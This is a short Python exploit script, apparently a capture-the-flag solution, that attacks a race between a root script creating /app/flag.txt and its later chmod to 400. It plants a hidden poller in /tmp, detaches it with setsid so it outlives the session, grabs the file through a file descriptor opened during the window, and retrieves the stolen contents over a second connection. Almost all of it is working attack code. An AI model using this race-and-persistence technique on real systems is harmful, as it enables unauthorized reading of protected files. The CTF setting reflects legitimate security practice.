# Untested sketch. Race on flag.txt: chal.sh creates it as root (umask mode) and
# only chmods 400 afterwards. A nobody-owned poller that survives the session
# can open it inside that window (open fd stays readable after chmod).
# Usage (stdin/stdout to the service):
#   1) python3 permission-denied.py trigger | <pipe to service>   -> starts poller, exits
#   2) open a second connection (any command, e.g. `true`)        -> recreates flag.txt
#   3) python3 permission-denied.py read | <pipe to service>      -> prints poller result
import re, sys, time
mode = sys.argv[1] if len(sys.argv) > 1 else "trigger"
POLLER = r'''import time, os
end = time.time() + 900
while time.time() < end:
    try:
        fd = os.open("/app/flag.txt", os.O_RDONLY)
    except OSError:
        continue
    time.sleep(0.3)
    d = os.pread(fd, 4096, 0)
    os.close(fd)
    if d.strip():
        open("/tmp/.fo", "wb").write(d)
        os._exit(0)
'''
if mode == "trigger":
    cmd = ("cat > /tmp/.p.py <<'EOF'\n" + POLLER + "EOF\n"
           "setsid python3 /tmp/.p.py </dev/null >/dev/null 2>&1 &\n"
           "exit\n")
else:
    cmd = "cat /tmp/.fo; echo; exit\n"
time.sleep(1)
sys.stdout.write(cmd)
sys.stdout.flush()
if mode != "trigger":
    data = sys.stdin.read()
    m = re.search(r"Alpaca\{[^}\s]*\}", data)
    if m:
        print(m.group(0), file=sys.stderr)
    else:
        print("no flag pattern in output", file=sys.stderr)
